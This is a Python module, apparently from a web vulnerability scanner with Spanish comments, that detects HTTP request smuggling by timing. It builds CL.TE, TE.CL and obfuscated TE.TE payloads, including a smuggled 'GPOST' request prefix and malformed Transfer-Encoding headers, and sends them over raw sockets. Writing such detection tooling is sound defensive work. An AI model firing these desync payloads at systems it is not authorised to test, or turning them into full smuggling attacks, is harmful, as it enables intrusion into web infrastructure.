"""Deteccion de HTTP Request Smuggling (CL.TE / TE.CL / TE.TE) mediante los
payloads de temporizacion documentados publicamente (metodologia de
PortSwigger "How to identify request smuggling vulnerabilities").

Deliberadamente esto NO es una regla de `scanner.active.rules`: no es
parametrica (no depende de puntos de inyeccion de query/form/json). Es
una propiedad de como el front-end (balanceador, CDN, reverse proxy) y
el back-end de una arquitectura con proxy intermedio interpretan de
forma DISTINTA los encabezados Content-Length y Transfer-Encoding en la
misma conexion TCP. Por eso se prueba una sola vez por host:puerto, no
por parametro ni por transaccion.

Por diseno, esta prueba:
  - Nunca envia un payload de contrabando real (dos solicitudes
    fusionadas que se "colarian" en la conexion de otro usuario). Solo
    abre SU PROPIA conexion nueva y mide si se queda esperando bytes
    que nunca llegan - exactamente lo que ocurre cuando front-end y
    back-end disienten sobre donde termina el cuerpo de la solicitud.
    La conexion se cierra en cuanto se recibe una respuesta o se agota
    la espera; nunca se reutiliza para enviar nada mas.
  - Es una tecnica de deteccion basada en temporizacion, igual que la
    inyeccion de comandos (`run_command_injection_checks`): un retraso
    no es prueba absoluta por si solo, por eso el hallazgo se reporta
    con confianza POTENTIAL y pide confirmacion manual.
  - Esta deshabilitada por defecto en `ActiveScanConfig`
    (`enable_http_smuggling=False`) y exige activacion explicita: aun
    siendo no destructiva, en un servidor realmente vulnerable puede
    dejar una peticion a medio procesar en el back-end hasta que el
    back-end mismo la descarte por su propio timeout (el mismo "costo"
    que ya asumen SSRF/XXE con su collaborator local, pero aqui contra
    el objetivo real en vez de localhost).
"""
from __future__ import annotations

import socket
import ssl
import time
from dataclasses import dataclass
from urllib.parse import urlsplit

from vulnforge.core.models import ConfidenceLevel, Severity
from vulnforge.core.scanner.finding import Finding

_CONNECT_TIMEOUT = 8.0
_RECV_TIMEOUT = 10.0
_DEFAULT_WAIT_SECONDS = 5.0
_DEFAULT_TIMING_SLACK_SECONDS = 2.0


def _open_socket(host: str, port: int, use_tls: bool) -> socket.socket:
    raw = socket.create_connection((host, port), timeout=_CONNECT_TIMEOUT)
    if use_tls:
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        return context.wrap_socket(raw, server_hostname=host)
    return raw


def _send_and_time(host: str, port: int, use_tls: bool, payload: bytes) -> float | None:
    """Envia `payload` por una conexion nueva y propia, y mide cuanto
    tarda en llegar el primer byte de respuesta (o el cierre de la
    conexion). Devuelve None si la conexion falla por completo (host
    inalcanzable, TLS rechazado, etc.) - eso no es evidencia de nada,
    asi que la prueba se descarta sin reportar un hallazgo.
    """
    try:
        sock = _open_socket(host, port, use_tls)
    except OSError:
        return None
    try:
        sock.settimeout(_RECV_TIMEOUT)
        start = time.perf_counter()
        try:
            sock.sendall(payload)
        except OSError:
            return None
        try:
            sock.recv(4096)
        except (socket.timeout, OSError):
            pass
        return time.perf_counter() - start
    finally:
        try:
            sock.close()
        except OSError:
            pass


def _control_payload(host: str, path: str) -> bytes:
    return (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n").encode()


def _cl_te_payload(host: str, path: str) -> bytes:
    # Content-Length dice 4 bytes ("1\r\nA"); un front-end que respeta
    # ese limite corta ahi y nunca reenvia el "\r\nX\r\n" final. Un
    # back-end que en cambio usa Transfer-Encoding espera el chunk de
    # datos completo ("A" + su \r\n terminador) y se queda esperando
    # los bytes que faltan -> se cuelga.
    body = b"1\r\nA\r\nX\r\n"
    headers = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Transfer-Encoding: chunked\r\n"
        "Content-Length: 4\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode()
    return headers + body


def _te_cl_payload(host: str, path: str) -> bytes:
    # Un front-end que respeta Transfer-Encoding reenvia el cuerpo
    # chunked completo. Un back-end que en cambio usa Content-Length: 4
    # solo lee los primeros 4 bytes del chunk-size ("5c\r\n") y deja el
    # resto del "contenido fusionado" sin procesar como parte de ESTA
    # solicitud, esperando a interpretarlo como el COMIENZO de la
    # siguiente - que nunca llega en esta misma conexion -> se cuelga.
    smuggled = (
        "GPOST / HTTP/1.1\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 15\r\n"
        "\r\n"
        "x=1\r\n"
        "0\r\n"
        "\r\n"
    ).encode()
    chunk_size_line = f"{len(smuggled):x}\r\n".encode()
    headers = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode()
    return headers + chunk_size_line + smuggled + b"0\r\n\r\n"


# TE.TE (desync por ofuscacion de Transfer-Encoding): ambos extremos
# dicen soportar "chunked", pero uno de los dos es enganado para NO
# tratarlo como tal agregando un segundo encabezado Transfer-Encoding
# ofuscado (valor invalido, TAB en vez de espacio, espacio antes de
# los dos puntos). Es la variante mas moderna de la metodologia de
# PortSwigger: muchos WAF/proxies ya filtran CL.TE/TE.CL obvios, pero
# no estas variantes ofuscadas. Mismo cuerpo smuggled que TE.CL (un
# componente que NO ve el chunked cae a Content-Length: 4 y deja el
# resto sin consumir, esperando el inicio de una solicitud siguiente
# que nunca llega en esta misma conexion -> se cuelga).
_TE_TE_OBFUSCATIONS = (
    "TE.TE (Transfer-Encoding duplicado con valor invalido)",
    "TE.TE (segundo Transfer-Encoding con TAB en el valor)",
    "TE.TE (espacio antes de los dos puntos)",
)
_TE_TE_HEADER_LINES = (
    "Transfer-Encoding: cow\r\n",
    "Transfer-Encoding:\tchunked\r\n",
    "Transfer-Encoding : identity\r\n",
)


def _te_te_payload(host: str, path: str, obfuscated_header_line: str) -> bytes:
    smuggled = (
        "GPOST / HTTP/1.1\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 15\r\n"
        "\r\n"
        "x=1\r\n"
        "0\r\n"
        "\r\n"
    ).encode()
    chunk_size_line = f"{len(smuggled):x}\r\n".encode()
    headers = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        f"{obfuscated_header_line}"
        "Connection: close\r\n"
        "\r\n"
    ).encode()
    return headers + chunk_size_line + smuggled + b"0\r\n\r\n"


@dataclass
class SmugglingResult:
    technique: str  # "CL.TE" | "TE.CL" | "TE.TE"
    probe_seconds: float
    control_seconds: float
    variant: str = ""


def detect_request_smuggling(
    url: str,
    wait_seconds: float = _DEFAULT_WAIT_SECONDS,
    timing_slack_seconds: float = _DEFAULT_TIMING_SLACK_SECONDS,
) -> list[SmugglingResult]:
    """Prueba CL.TE, TE.CL y TE.TE (3 variantes de ofuscacion) contra el
    host:puerto de `url`. Devuelve una entrada por tecnica cuyo sondeo
    tardo consistentemente mas que la solicitud de control, lo cual es
    compatible con un desacuerdo real entre front-end y back-end sobre
    donde termina el cuerpo.
    """
    parts = urlsplit(url)
    use_tls = parts.scheme == "https"
    host = parts.hostname or ""
    port = parts.port or (443 if use_tls else 80)
    path = parts.path or "/"
    if not host:
        return []

    control_seconds = _send_and_time(host, port, use_tls, _control_payload(host, path))
    if control_seconds is None:
        return []

    results: list[SmugglingResult] = []
    for technique, builder in (("CL.TE", _cl_te_payload), ("TE.CL", _te_cl_payload)):
        probe_seconds = _send_and_time(host, port, use_tls, builder(host, path))
        if probe_seconds is None:
            continue
        delay = probe_seconds - control_seconds
        if delay >= (wait_seconds - timing_slack_seconds):
            results.append(
                SmugglingResult(technique=technique, probe_seconds=probe_seconds, control_seconds=control_seconds)
            )

    for variant, header_line in zip(_TE_TE_OBFUSCATIONS, _TE_TE_HEADER_LINES):
        probe_seconds = _send_and_time(host, port, use_tls, _te_te_payload(host, path, header_line))
        if probe_seconds is None:
            continue
        delay = probe_seconds - control_seconds
        if delay >= (wait_seconds - timing_slack_seconds):
            results.append(
                SmugglingResult(
                    technique="TE.TE", probe_seconds=probe_seconds, control_seconds=control_seconds, variant=variant,
                )
            )
            break  # una variante de TE.TE alcanza; no hace falta probar las otras 2

    return results


def build_smuggling_findings(url: str, results: list[SmugglingResult]) -> list[Finding]:
    findings: list[Finding] = []
    for result in results:
        findings.append(
            Finding(
                rule_id=f"HTTP_REQUEST_SMUGGLING_{result.technique.replace('.', '_')}",
                title=f"Posible HTTP Request Smuggling ({result.technique})",
                category="HTTP Request Smuggling",
                severity=Severity.HIGH.value,
                confidence=ConfidenceLevel.POTENTIAL.value,
                url=url,
                method="POST",
                evidence=(
                    f"Sondeo {result.technique}{f' ({result.variant})' if result.variant else ''}: "
                    f"{result.probe_seconds:.1f}s esperando respuesta. "
                    f"Control (solicitud normal, conexion propia): {result.control_seconds:.1f}s. "
                    "No se envio ningun payload de contrabando real contra otros usuarios; esta "
                    "prueba solo abrio su propia conexion y midio si se quedaba esperando bytes "
                    "que nunca llegaron."
                ),
                description=(
                    "El servidor tarda de forma anormal en responder a una solicitud con "
                    "encabezados Content-Length y Transfer-Encoding ambiguos, en comparacion con "
                    "una solicitud de control identica. Es una tecnica de deteccion por "
                    "temporizacion: no concluyente por si sola. Confirmar manualmente con la "
                    "arquitectura real de front-end/back-end antes de reportarlo como certero."
                ),
                recommendation=(
                    "Normalizar como el front-end (balanceador, CDN, reverse proxy) y el back-end "
                    "interpretan Content-Length y Transfer-Encoding: rechazar solicitudes que "
                    "traigan ambos encabezados, o unificar la logica de parsing entre ambos "
                    "componentes (idealmente servir HTTP/2 de punta a punta, que no sufre esta "
                    "ambiguedad)."
                ),
                engine="active",
            )
        )
    return findings
